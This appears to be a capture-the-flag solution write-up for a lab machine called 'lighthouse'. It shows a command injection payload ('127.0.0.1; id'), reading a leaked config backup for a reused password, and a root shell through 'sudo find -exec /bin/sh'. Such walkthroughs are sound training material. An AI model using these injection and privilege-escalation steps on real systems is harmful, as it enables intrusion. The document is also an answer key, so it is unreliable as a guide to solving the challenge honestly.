# machine-lighthouse — solution

A single `machine`-profile host. Two flags: `user` (keeper) and `root`.

Exposed: `80/http` (Lighthouse panel) and `22/ssh`. The attackbox can reach both, but the
command injection reflects its output, so the foothold works from a plain browser too.

## 1. Foothold — OS command injection (www-data)

The **Network diagnostics** page runs `ping -c 1 <host>` with `shell=True`. Inject a second
command:

```
POST /diagnostics
host=127.0.0.1; id
```

The response reflects `uid=33(www-data)`. You have RCE as `www-data`.

## 2. Lateral movement — leak the keeper's password

`www-data` cannot read the flags (`user.txt` is `keeper:400`, `root.txt` is `root:400`), but a
stale config backup sits next to the app and is world-readable:

```
127.0.0.1; cat /var/www/app/config.py.bak
```

It reveals `MAINTENANCE_PASSWORD = "Beacon-Keeper-1987"`, reused as keeper's SSH password.

## 3. User flag — SSH as keeper

```
ssh keeper@<host> -p <ssh-port>      # password: Beacon-Keeper-1987
cat ~/user.txt                       # FLAG_USER
```

(`su keeper` from the webshell works too, e.g. over a reverse shell to the attackbox.)

## 4. Root flag — sudo find (GTFOBins)

`sudo -l` shows `(root) NOPASSWD: /usr/bin/find`. `find` can exec a command as root:

```
sudo find /root/root.txt -exec cat {} \;     # FLAG_ROOT
# or a full shell: sudo find . -exec /bin/sh \; -quit
```

## Notes

- Flags are written by the entrypoint (as root) with correct owners/modes and are **never** present
  in any process environment: services launch under `env -i`.
- `solve.py` automates steps 1–4 from inside the attackbox and compares against `EXPECTED_FLAGS`.
